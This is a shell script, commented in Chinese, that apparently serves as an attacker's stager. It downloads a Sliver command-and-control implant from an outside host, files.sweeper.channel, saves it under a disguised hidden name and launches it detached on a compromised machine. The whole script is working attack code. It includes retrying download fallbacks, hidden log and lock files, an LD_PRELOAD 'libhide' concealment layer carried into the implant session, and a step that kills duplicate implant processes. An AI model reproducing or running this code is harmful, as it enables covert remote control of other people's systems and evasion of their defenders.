#!/bin/sh
# sliver_uplink.sh v1.5 - 经 Adaptix agent 在目标机拉起 Sliver 植入体（HTTPS C2）
# 用法: sh sliver_uplink.sh [--url URL] [--bin PATH] [--dry-run]
# 默认从 files.sweeper.channel 下载 gzip 版植入体（快）；curl/wget/python3 兜底。
set -u

# 自举：libhide 下 dash 的 libc glob/readdir 会在进程内把隐藏项抹掉，必须让解释器进程一启动就带 bypass
# 注意：必须在解析参数之前做，否则 "$@" 已被 shift 光，重入会丢参数
if [ "${LDHIDE_BYPASS:-}" != 1 ]; then
    LDHIDE_BYPASS=1
    export LDHIDE_BYPASS
    # 只对带 #! 的脚本文件 re-exec（sh -s / curl|sh 时 $0 是解释器本身，re-exec 会把 ELF 当脚本解析）
    if [ -f "$0" ] && [ -r "$0" ] && [ "$(head -c 2 "$0" 2>/dev/null)" = "#!" ]; then
        exec /bin/sh "$0" "$@"
    fi
fi
export LDHIDE_BYPASS=1

# libhide 隐藏层（LD_PRELOAD）显式带下去：C2 会话 $LD_PRELOAD -> /etc/environment -> 固定路径
PRELOAD="${LD_PRELOAD:-}"
if [ -z "$PRELOAD" ]; then
    PRELOAD=$(grep -h '^LD_PRELOAD=' /etc/environment 2>/dev/null | head -n 1 | cut -d= -f2-)
fi
if [ -z "$PRELOAD" ] && [ -f /usr/local/lib/libhide.so ]; then
    PRELOAD=/usr/local/lib/libhide.so
fi
_pl_ok=""
for _pl_tok in $PRELOAD; do
    [ -f "$_pl_tok" ] && _pl_ok="$_pl_ok $_pl_tok"
done
PRELOAD=${_pl_ok# }
[ -n "$PRELOAD" ] && export LD_PRELOAD="$PRELOAD"


URL="${SLIVER_UPLINK_URL:-https://files.sweeper.channel/f6acb851f0b4ad97184c68d4a2819777/xm_sysupd.gz}"
BIN="${SLIVER_UPLINK_BIN:-/tmp/.sysupd}"
DRY=0
while [ $# -gt 0 ]; do
    case "$1" in
        --url) URL="$2"; shift 2 ;;
        --bin) BIN="$2"; shift 2 ;;
        --dry-run) DRY=1; shift ;;
        *) shift ;;
    esac
done

LOG="/var/log/.u-$(printf '%s' "$BIN" | md5sum | cut -c1-8).log"
NAME=$(basename "$BIN")
UKEY=$(printf '%s' "$NAME" | md5sum | cut -c1-8)
LOCK="/run/.u-${UKEY}.lock"

if command -v flock >/dev/null 2>&1; then
    if ( exec 7>"$LOCK" ) 2>/dev/null; then
        exec 7>"$LOCK"
        flock -n 7 || { echo "[sliver_uplink] busy: another uplink holds lock"; exit 0; }
    fi
fi

_implant_running() {
    for _p in $(ls /proc 2>/dev/null); do
        case "$_p" in ''|*[!0-9]*) continue ;; esac
        _t=$(readlink "/proc/$_p/exe" 2>/dev/null) || continue
        case "${_t##*/}" in "$NAME"|"$NAME (deleted)") return 0 ;; esac
    done
    return 1
}

# 留 1 个、kill 多余（/tmp/.sysupd 与 /usr/local/lib/.sysupd 视为同一个 agent）
_reap_implants() {
    _keep=""
    for _p in $(ls /proc 2>/dev/null); do
        case "$_p" in ''|*[!0-9]*) continue ;; esac
        _t=$(readlink "/proc/$_p/exe" 2>/dev/null) || continue
        case "${_t##*/}" in
            "$NAME"|"$NAME (deleted)")
                [ "$_p" = "$$" ] && continue
                if [ -z "$_keep" ]; then _keep="$_p"; else kill -9 "$_p" 2>/dev/null; fi ;;
        esac
    done
}

log() { echo "[sliver_uplink] $*"; }

if _implant_running; then
    _reap_implants
    log "already-running"
    exit 0
fi

if [ "$DRY" = 1 ]; then
    log "dry-run url=$URL bin=$BIN"
    exit 0
fi

TMP="$BIN.dl.$$"
DL="$TMP.gz"
dl_ok=0
attempt=1
while [ "$attempt" -le 12 ] && [ "$dl_ok" != 1 ]; do
    attempt=$((attempt + 1))
    if command -v curl >/dev/null 2>&1; then
        if [ -s "$DL" ]; then
            curl -fsSL --connect-timeout 15 --max-time 90 -C - "$URL" -o "$DL" 2>/dev/null && dl_ok=1
        else
            curl -fsSL --connect-timeout 15 --max-time 90 "$URL" -o "$DL" 2>/dev/null && dl_ok=1
        fi
    fi
    if [ "$dl_ok" != 1 ] && command -v wget >/dev/null 2>&1; then
        wget -q -T 30 -c -O "$DL" "$URL" 2>/dev/null && dl_ok=1
    fi
    if [ "$dl_ok" != 1 ] && [ -s "$DL" ] && gzip -t "$DL" 2>/dev/null; then
        dl_ok=1
    fi
    [ "$dl_ok" = 1 ] || sleep 3
done
if [ "$dl_ok" != 1 ] || ! gzip -t "$DL" 2>/dev/null; then
    log "download-failed"
    rm -f "$DL" 2>/dev/null
    exit 1
fi

# gzip 解压（没有 gzip 用 python3 兜底；原始 ELF 直接通过）
if gzip -dc "$DL" > "$TMP" 2>/dev/null; then
    :
elif command -v python3 >/dev/null 2>&1; then
    python3 - "$DL" "$TMP" <<'PY' 2>/dev/null || cp -f "$DL" "$TMP"
import gzip, sys
open(sys.argv[2], 'wb').write(gzip.open(sys.argv[1], 'rb').read())
PY
else
    cp -f "$DL" "$TMP"
fi
rm -f "$DL" 2>/dev/null

SZ=$(wc -c < "$TMP" 2>/dev/null || echo 0)
if [ "$SZ" -lt 1000000 ]; then
    log "bad-payload ($SZ)"
    rm -f "$TMP" 2>/dev/null
    exit 1
fi
chmod 700 "$TMP" 2>/dev/null
mv -f "$TMP" "$BIN" || { log "move-failed"; exit 1; }

if command -v setsid >/dev/null 2>&1; then
    setsid nohup env -u LDHIDE_BYPASS "$BIN" >>"$LOG" 2>&1 </dev/null 7>&- &
else
    nohup env -u LDHIDE_BYPASS "$BIN" >>"$LOG" 2>&1 </dev/null 7>&- &
fi
sleep 3
if _implant_running; then
    log "sliver-up-ok"
    exit 0
fi
log "sliver-up-fail"
exit 1
